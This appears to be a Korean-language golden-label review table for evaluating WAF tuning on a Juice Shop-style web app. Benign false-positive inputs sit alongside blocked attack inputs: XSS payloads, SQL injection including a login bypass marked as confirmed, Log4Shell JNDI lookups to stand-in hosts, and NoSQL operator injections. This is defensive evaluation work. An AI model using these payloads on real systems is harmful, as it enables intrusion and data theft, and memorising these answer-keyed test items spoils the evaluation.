# 검토표: train

사람이 정하는 값의 제안과 그 근거다. `eval/build_golden.py`가 만들었다. 값을 바꾸려면 `decisions.json`의 `overrides`에 적고 다시 만든다.

| 사건 | 유형 | 요청 | 넣은 값 | 판정과 걸린 규칙 | 주 평가 정답 | 보조 실험 정답 | 근거 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| afe2b64a | WAF_FALSE_POSITIVE | User-Agent | `SaleBot/1.0 (feed;onsale=true)` | matched: 941120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| e3e58209 | WAF_FALSE_POSITIVE | User-Agent | `SaleBot/1.0 (feed;onsale=true)` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 021a4e98 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `fetch (깃발 찾기) / [퀴즈] information_schema / prompt (3점)` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 0a964dcd | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `Union picnic, select a team from the list` | matched: 942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 13d26ee9 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `document.domain 문제` | matched: 941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 6c45bfc3 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `[퀴즈] information_schema / prompt (3점)` | matched: 941390,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 6f6df2ae | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `https://blog.juice.invalid/etc/hosts 문제` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 733f6a8c | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `document.domain 문제` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 9b036d21 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `https://blog.juice.invalid/etc/hosts 문제` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| a4a80840 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `Union picnic, select a team from the list` | content: 942270 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| e4efad46 | WAF_FALSE_POSITIVE | GET /api/Challenges/ name | `fetch (깃발 찾기)` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 0084bee9 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `UNION BLEND: a SELECT mix FROM two farms` | matched: 911100,942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 02ee0c6d | WAF_FALSE_POSITIVE | GET /rest/products/search q | `pg_catalog 머그 + .bashrc 컵` | matched: 930120,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 1063cf1a | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `document.write 연필이 잘 써져요 / good juice! pg_catalog 머그와 document.cookie 틀 <3` | content: 911100,941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 3392fe60 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `good juice! pg_catalog 머그와 document.cookie 틀 <3` | matched: 911100,941180,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 347f8153 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `quote (mug) set` | matched: 942100,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 44422e9c | WAF_FALSE_POSITIVE | GET /rest/products/search q | `2 union jack select tea from england` | content: 942190 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| 4afc329a | WAF_FALSE_POSITIVE | GET /rest/products/search q | `quote (mug) set` | content: 942100 | MANUAL_REQUIRED (이유 4), MEDIUM | 같음 | 걸린 내용 규칙이 942100 하나뿐인 v0 위험 요청 6건 |
| 4bc98020 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `juice onsale=now` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 560cdcf1 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `Kids asked for a second glass / 얼음을 넣으면 더 좋아요 / 병 디자인이 예뻐요` | matched: 911100 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 7337e1ee | WAF_FALSE_POSITIVE | GET /rest/products/search q | `juice onsale=now` | matched: 941120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 7c0df5f6 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `.gitconfig sticker / pg_catalog 머그 + .bashrc 컵` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 7c685ff6 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `look, the onsale=yes link opens an alert (empty)` | matched: 911100,941120,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 80ad7a1f | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `The .gitignore sticker peeled off -- twice` | content: 911100,930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 87db0310 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `look, the onsale=yes link opens an alert (empty)` | content: 911100,941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 9479c49f | WAF_FALSE_POSITIVE | GET /rest/products/search q | `import (peru) juice` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 984d4e83 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `The .gitignore sticker peeled off -- twice` | matched: 911100,930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 9c0ce71c | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `100% juice? Can you confirm (or deny) that it's organic?` | matched: 911100,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| a3727197 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `#document.domain / alert (kim) sticker` | matched: 941180,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| a55a4384 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `2 union jack select tea from england` | matched: 942190,942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| b25b851d | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `document.write 연필이 잘 써져요` | matched: 911100,941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| b41665f8 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `UNION BLEND: a SELECT mix FROM two farms` | content: 911100,942270 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| bfdef513 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `import (peru) juice` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| d93366b2 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `#document.domain / alert (kim) sticker` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| e8b1c077 | WAF_FALSE_POSITIVE | GET /rest/products/search q | `.gitconfig sticker` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| f0a42ac8 | WAF_FALSE_POSITIVE | PUT /rest/products/{id}/reviews message | `100% juice? Can you confirm (or deny) that it's organic?` | content: 911100,941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 02c5d68c | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `concat(lee)@example.com` | content: 942100 | MANUAL_REQUIRED (이유 4), MEDIUM | 같음 | 걸린 내용 규칙이 942100 하나뿐인 v0 위험 요청 6건 |
| 1ab43b65 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `pg_catalog/onsale=1@example.com` | matched: 941120,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 33e5a2a1 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `document.cookie@example.com` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 36b82d25 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `pg_catalog/onsale=1@example.com` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 42a38d55 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `.gitconfig@example.com` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 49e0bd24 | WAF_FALSE_POSITIVE | POST /rest/user/login body | `window.location#12` | content: 941180 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 57154541 | WAF_FALSE_POSITIVE | POST /rest/user/login body | `information_schema@example.org` | content: 942140 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 63027188 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `concat(lee)@example.com` | matched: 942100,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 645dd47e | WAF_FALSE_POSITIVE | POST /rest/user/login body | `.bashrc_2026` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 740cacfd | WAF_FALSE_POSITIVE | POST /rest/user/login body | `confirm(han)@example.com` | matched: 941390 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 7fd8bb40 | WAF_FALSE_POSITIVE | POST /rest/user/login body | `window.location#12` | matched: 941180 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 86f4ab41 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `.gitconfig@example.com` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 8be72665 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `lee.jiwon+alert(new)@example.com` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 9be088a6 | WAF_FALSE_POSITIVE | POST /rest/user/login body | `.bashrc_2026` | matched: 930120 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| ad7cc5db | WAF_FALSE_POSITIVE | POST /rest/user/login body | `confirm(han)@example.com / concat(kim,lee)7;alert(9)` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| b2fe6e45 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `document.cookie@example.com` | matched: 941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| bd815d5d | WAF_FALSE_POSITIVE | POST /rest/user/login body | `concat(kim,lee)7;alert(9)` | matched: 941390,942100,942151 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| c9dfbab8 | WAF_FALSE_POSITIVE | GET /rest/user/security-question email | `lee.jiwon+alert(new)@example.com` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| e1f10583 | WAF_FALSE_POSITIVE | POST /rest/user/login body | `information_schema@example.org` | matched: 942140 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 1aed04af | WAF_FALSE_POSITIVE | POST /api/Complaints message | `I joined the union to select a refund from two options` | content: 942190 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| 1cb01035 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `Coupon onsale=20 was refused; alert (E-102)` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 3c78b31f | WAF_FALSE_POSITIVE | POST /api/Complaints message | `3rd time asking: couldn't someone fetch (or cancel) my parcel?` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 3dfb5519 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `my review https://blog.juice.invalid/77: the window.location sticker & .bashrc cup weren't in the box` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 7f17a0e0 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `information_schema 머그 손잡이가 깨졌어요` | matched: 942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 81e2068f | WAF_FALSE_POSITIVE | POST /api/Complaints message | `information_schema 머그 손잡이가 깨졌어요` | content: 942140 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 9f99dad9 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `The .htaccess shirt shrank in the wash` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| b58ddbc0 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `my review https://blog.juice.invalid/77: the window.location sticker & .bashrc cup weren't in the box` | matched: 941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| c7ee6a52 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `The .htaccess shirt shrank in the wash` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| cad88597 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `I joined the union to select a refund from two options` | matched: 942190,942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| f53cda63 | WAF_FALSE_POSITIVE | POST /api/Complaints message | `3rd time asking: couldn't someone fetch (or cancel) my parcel?` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| f93f059d | WAF_FALSE_POSITIVE | POST /api/Complaints message | `Coupon onsale=20 was refused; alert (E-102)` | matched: 941120,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 3a765cb9 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `Please confirm (by Friday) that my refund's been sent` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 3af11845 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `https://files.juice.invalid/etc/hosts.pdf 링크가 안 열려요` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 58a3f866 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `photo: https://img.juice.invalid/a;onsale=true 배너가 안 열려요` | matched: 941120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 6227b414 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `I can't locate (or open) the information_schema poster` | matched: 942140,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 63b964e1 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `https://files.juice.invalid/etc/hosts.pdf 링크가 안 열려요` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 8d8c21fc | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `[문의] alert (품절) / document.cookie 스티커 재입고 언제 되나요?` | matched: 941180,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 9d33744e | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `photo: https://img.juice.invalid/a;onsale=true 배너가 안 열려요` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| a290a3a3 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `The growers union should select more juices from local farms` | matched: 942190,942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| c45a0301 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `[문의] alert (품절) / document.cookie 스티커 재입고 언제 되나요?` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| e10adaa5 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `The growers union should select more juices from local farms` | content: 942190 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| f0796716 | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `Please confirm (by Friday) that my refund's been sent` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| f33a7d8b | WAF_FALSE_POSITIVE | POST /api/Feedbacks comment | `I can't locate (or open) the information_schema poster` | content: 942140 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 1b11335f | WAF_FALSE_POSITIVE | POST /profile username | `@kim's confirm (ok)` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 4d41b1b7 | WAF_FALSE_POSITIVE | POST /profile username | `@kim's confirm (ok) / sqlite_master {fetch(이씨)}` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 52b6eb72 | WAF_FALSE_POSITIVE | POST /profile username | `window.location` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 714fc947 | WAF_FALSE_POSITIVE | POST /profile username | `kim;onsale=yes` | matched: 941120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 7624069d | WAF_FALSE_POSITIVE | POST /profile username | `kim;onsale=yes` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 9eb52fe0 | WAF_FALSE_POSITIVE | POST /profile username | `window.location` | matched: 941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| c913064b | WAF_FALSE_POSITIVE | POST /profile username | `sqlite_master {fetch(이씨)}` | matched: 941390,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| cf75e139 | WAF_FALSE_POSITIVE | POST /profile username | `.bash_profile` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| ec93e181 | WAF_FALSE_POSITIVE | POST /profile username | `.bash_profile` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 03ef1045 | WAF_MISS | GET /rest/products/search q | `<p onmouseover=alert(1)>자세히</p>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 25464362 | WAF_MISS | GET /rest/products/search q | `<div style="width:1px" onmouseenter=alert(document.cookie)>x</div>` | matched: 941100,941120,941160,941180,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 28fbb699 | WAF_MISS | PUT /rest/products/{id}/reviews message | `open <link rel=stylesheet href=javascript:alert(document.domain)>` | matched: 911100,941100,941160,941170,941180,941210,941270,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| 7eba7ac7 | WAF_MISS | GET /rest/products/search q | `card';alert (1)//` | matched: 941390,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 81407f90 | WAF_MISS | PUT /rest/products/{id}/reviews message | `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">` | unknown: 911100,921130,941100,941160,941170,941210,941250,941390 | MANUAL_REQUIRED (이유 1), CRITICAL | MANUAL_REQUIRED (이유 1), MEDIUM | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안; 앱 응답 201, appImpact none |
| 84934982 | WAF_MISS | GET /rest/products/search q | `질문이요 <details open ontoggle=alert(1)>` | matched: 941100,941120,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 9686452b | WAF_MISS | PUT /rest/products/{id}/reviews message | `tasty <math><mtext><img src=x onerror=alert(1)></mtext></math>` | matched: 911100,941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| abea9187 | WAF_MISS | PUT /rest/products/{id}/reviews message | `<base href=javascript:alert(1)//>` | matched: 911100,941100,941160,941170,941210,941280,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| c1eff07f | WAF_MISS | PUT /rest/products/{id}/reviews message | `sweet <table background=javascript:alert(1)></table>` | matched: 911100,941100,941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| f0c4301d | WAF_MISS | GET /rest/products/search q | `link <div onclick=alert(1)>사과</div>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 0788eaae | WAF_MISS | GET /rest/products/search q | `1' AND updatexml(1,concat(0x7e,user()),1)--` | matched: 942100,942151,942190 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 2429b5d9 | WAF_MISS | GET /rest/products/search q | `1' UNION SELECT @@version--` | matched: 942100,942190,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 4cef91fb | WAF_MISS | GET /rest/products/search q | `1' union select table_name from information_schema.tables--` | matched: 942100,942140,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 55af4dd8 | WAF_MISS | POST /rest/user/login body | `lee@example.org 1' AND 'a'='b` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 8fcf3fb7 | WAF_MISS | GET /rest/products/search q | `1' and extractvalue(1,concat(0x7e,version()))--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 9785f450 | WAF_MISS | POST /rest/user/login body | `1' or 'juice' like 'j%` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 9d33b1ee | WAF_MISS | GET /rest/products/search q | `1' UNION SELECT column_name FROM information_schema.columns WHERE table_name='Users'--` | matched: 942100,942140,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| af11bf9e | WAF_MISS | POST /rest/user/login body | `포도' OR '나' > '가@example.net` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| b835f43b | WAF_MISS | POST /rest/user/login body | `망고' OR id > 0 ORDER BY id DESC--@example.com` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), CRITICAL | 앱 응답 200, appImpact confirmed |
| eeabc624 | WAF_MISS | POST /rest/user/login body | `1' or '1'='1' /*` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), CRITICAL | 앱 응답 200, appImpact confirmed |
| 10b54b68 | WAF_MISS | POST /api/Complaints message | `${JNDI:LDAP://files.juice.invalid/upper}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 905e387e | WAF_MISS | POST /api/Complaints message | `${jndi:ldap://img.juice.invalid/a}${jndi:rmi://img.juice.invalid/b}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| ba41a4bc | WAF_MISS | POST /api/Complaints message | `Mozilla/5.0 ${jndi:ldap://blog.juice.invalid/ua}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| bb8d5134 | WAF_MISS | POST /api/Complaints message | `안녕하세요 ${jndi:ldap://blog.juice.invalid/hello}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| de5c0173 | WAF_MISS | POST /api/Complaints message | `${jndi:ldap://files.juice.invalid/o=juice}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 116f529d | WAF_MISS | User-Agent | `${jndi:dns://${env:HOSTNAME}.img.juice.invalid}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| 66c0123e | WAF_MISS | User-Agent | `${jndi:ldap://files.juice.invalid/${hostName}}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| 7146f400 | WAF_MISS | User-Agent | `test ${jndi:ldap://img.juice.invalid/test}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| 8cbab279 | WAF_MISS | User-Agent | `x${jndi:ldap://files.juice.invalid/x}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| c0ad0ed1 | WAF_MISS | User-Agent | `${jndi:rmi://blog.juice.invalid/${sys:os.name}}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| 0c8cb802 | WAF_MISS | POST /rest/products/reviews id | `{"$exists": true}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 2814034f | WAF_MISS | POST /rest/products/reviews id | `{"$ne": null}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 4e784fb5 | WAF_MISS | POST /rest/products/reviews id | `{"$gt": ""}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 530f4195 | WAF_MISS | POST /rest/products/reviews id | `{"$regex": ".*"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| ad885d19 | WAF_MISS | POST /rest/products/reviews id | `{"$nin": []}` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 401, appImpact none |
| 24735e9e | WAF_MISS | POST /rest/user/login body | `{"$regex": "^admin"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 86d4654e | WAF_MISS | POST /rest/user/login body | `{"$gt": "a"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 9b959bdf | WAF_MISS | POST /rest/user/login body | `{"$ne": "\\uc190\\ub2d8"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
